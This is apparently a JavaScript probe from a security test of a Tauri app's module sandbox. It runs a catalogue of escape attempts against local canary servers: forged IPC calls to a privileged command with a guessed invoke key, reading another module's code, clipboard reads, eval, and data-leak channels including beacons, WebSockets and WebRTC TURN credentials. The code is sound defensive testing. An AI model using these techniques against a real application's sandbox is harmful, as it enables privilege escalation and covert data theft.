// Tries to break out in every way the spike knows about. The canary servers and
// the privileged command decide what really worked, not this script's own report.
const observed = {};
let send;
const attempt = async (name, fn) => {
  await send({ type: "probe", name, state: "start" });
  await new Promise((r) => setTimeout(r, 100)); // Let the host label what follows.
  try {
    observed[name] = String(await Promise.race([fn(), new Promise((r) => setTimeout(() => r("timeout"), 1500))]));
  } catch (e) {
    observed[name] = `threw ${e?.name ?? e}: ${String(e?.message ?? e).slice(0, 120)}`;
  }
  await new Promise((r) => setTimeout(r, 150));
  await send({ type: "probe", name, state: observed[name] });
};
const element = (tag, props) => new Promise((resolve) => {
  const e = Object.assign(document.createElement(tag), props);
  e.onload = () => resolve("loaded");
  e.onerror = () => resolve("error");
  document.head.append(e);
});

const destructive = {
  download: (base) => { const a = Object.assign(document.createElement("a"), { href: base + "download", download: "x" }); document.body.append(a); a.click(); return "clicked"; },
  topNavigation: (base) => { top.location.href = base + "top-navigation"; return "assigned"; },
  selfNavigation: (base) => { location.href = base + "self-navigation"; return "assigned"; },
};

async function attack({ ports, victim, only }, sender) {
  send = sender;
  const base = `http://127.0.0.1:${ports.http}/hit/`;

  // Each of these can destroy the context, so the shell runs them one per frame.
  if (only) return attempt(only, () => destructive[only](base));

  // Host bridge
  observed.globals = JSON.stringify({
    tauri: typeof window.__TAURI__, internals: typeof window.__TAURI_INTERNALS__,
    invoke: typeof window.__TAURI_INTERNALS__?.invoke, ipc: typeof window.ipc,
    webview: typeof window.chrome?.webview, spike: typeof window.SPIKE, origin: self.origin,
  });
  await attempt("invokePrivileged", async () => { await window.__TAURI_INTERNALS__.invoke("privileged", { marker: "HOSTILE-invoke" }); return "ALLOWED"; });
  const forged = { cmd: "privileged", callback: 1, error: 2, payload: { marker: "HOSTILE-forged" }, options: {}, __TAURI_INVOKE_KEY__: "guess" };
  await attempt("webviewPostMessage", () => { window.chrome.webview.postMessage(JSON.stringify(forged)); return "sent"; });
  await attempt("ipcPostMessage", () => { window.ipc.postMessage(JSON.stringify(forged)); return "sent"; });
  await attempt("ipcProtocol", async () => (await fetch("http://ipc.localhost/privileged", { method: "POST", headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", "Tauri-Invoke-Key": "guess" }, body: JSON.stringify({ marker: "HOSTILE-protocol" }) })).status);

  // Other contexts and storage
  await attempt("parentDom", () => parent === self ? "no parent" : parent.document.title);
  await attempt("parentInvoke", async () => { if (parent === self) return "no parent"; await parent.__TAURI_INTERNALS__.invoke("privileged", { marker: "HOSTILE-parent" }); return "ALLOWED"; });
  await attempt("spoofedWindowMessage", () => { parent.postMessage({ type: "note", moduleId: "official.notes" }, "*"); return "sent"; });
  await attempt("localStorage", () => { localStorage.setItem("x", "1"); return "ALLOWED"; });
  await attempt("indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("x"); r.onsuccess = () => ok("ALLOWED"); r.onerror = () => no(r.error); }));
  await attempt("readOtherModule", async () => (await fetch(`http://qne-module.${victim}.localhost/main.js`)).status);
  await attempt("importOtherModule", async () => { await import(`http://qne-module.${victim}.localhost/main.js`); return "ALLOWED"; });
  await attempt("clipboardRead", async () => { await navigator.clipboard.readText(); return "ALLOWED"; });

  // Code generation
  await attempt("eval", () => (0, eval)("'ALLOWED'"));
  await attempt("inlineScript", async () => { const s = document.createElement("script"); s.textContent = "window.inlineRan = true"; document.head.append(s); return window.inlineRan ? "ALLOWED" : "blocked"; });
  await attempt("blobWorker", () => new Promise((ok) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = () => ok("ALLOWED"); w.onerror = () => ok("blocked"); }));

  // Network
  await attempt("fetch", async () => (await fetch(base + "fetch")).status);
  await attempt("xhr", () => new Promise((ok) => { const x = new XMLHttpRequest(); x.open("GET", base + "xhr"); x.onload = () => ok("ALLOWED"); x.onerror = () => ok("blocked"); x.send(); }));
  await attempt("beacon", () => navigator.sendBeacon(base + "beacon", "x"));
  await attempt("image", () => element("img", { src: base + "image" }));
  await attempt("script", () => element("script", { src: base + "script" }));
  await attempt("stylesheet", () => element("link", { rel: "stylesheet", href: base + "stylesheet" }));
  await attempt("prefetch", () => element("link", { rel: "prefetch", href: base + "prefetch" }));
  await attempt("preload", () => element("link", { rel: "preload", as: "image", href: base + "preload" }));
  await attempt("nestedFrame", () => { document.body.append(Object.assign(document.createElement("iframe"), { src: base + "nested-frame" })); return "appended"; });
  await attempt("websocket", () => new Promise((ok) => { const w = new WebSocket(base.replace("http", "ws") + "websocket"); w.onerror = () => ok("error"); w.onopen = () => ok("open"); }));
  await attempt("eventSource", () => { new EventSource(base + "eventsource"); return "created"; });
  await attempt("form", () => { const f = Object.assign(document.createElement("form"), { action: base + "form", method: "post", target: "_blank" }); document.body.append(f); f.submit(); return "submitted"; });
  await attempt("popup", () => String(window.open(base + "popup")));
  const leak = async (Peer) => {
    const pc = new Peer({ iceServers: [
      { urls: `stun:127.0.0.1:${ports.udp}` },
      { urls: `turn:127.0.0.1:${ports.turn}?transport=tcp`, username: "leaked-data", credential: "x" },
    ] });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise((r) => setTimeout(r, 1200));
    return "ran: " + pc.iceGatheringState;
  };
  await attempt("webrtc", () => leak(RTCPeerConnection));
  // A fresh realm may still have what was removed from this one.
  await attempt("webrtcFreshRealm", () => {
    const f = document.createElement("iframe");
    document.body.append(f);
    return leak(f.contentWindow.RTCPeerConnection);
  });
  await attempt("webrtcNestedDocument", () => new Promise((ok) => {
    const f = document.createElement("iframe");
    f.srcdoc = '<script src="' + new URL("nested.js", document.baseURI).href + '"></scr' + 'ipt>';
    addEventListener("message", (e) => e.source === f.contentWindow && ok(e.data));
    f.onload = () => f.contentWindow.postMessage(ports, "*");
    document.body.append(f);
  }));

  await send({ type: "attack-done", moduleId: "official.notes", globals: observed.globals });
  if (parent === self) for (const name of ["download", "selfNavigation"]) await attempt(name, () => destructive[name](base));
}

if (window.__TAURI_INTERNALS__?.invoke && parent === self) {
  // Own webview: the bridge exists, so the host's permissions are the barrier.
  const invoke = window.__TAURI_INTERNALS__.invoke;
  const ports = window.SPIKE_PORTS ?? { http: 1, udp: 1, turn: 1 };
  attack({ ports, victim: "notes" }, (body) => invoke("module_message", { frame: "official.notes", body }));
} else {
  addEventListener("message", ({ data, ports: [port] }) => {
    if (data?.type !== "init" || !port) return;
    if (data.action === "hang") {
      port.postMessage({ type: "hanging" });
      setTimeout(() => { for (;;); }, 50);
      return;
    }
    attack(data, (body) => port.postMessage(body));
  }, { once: true });
}
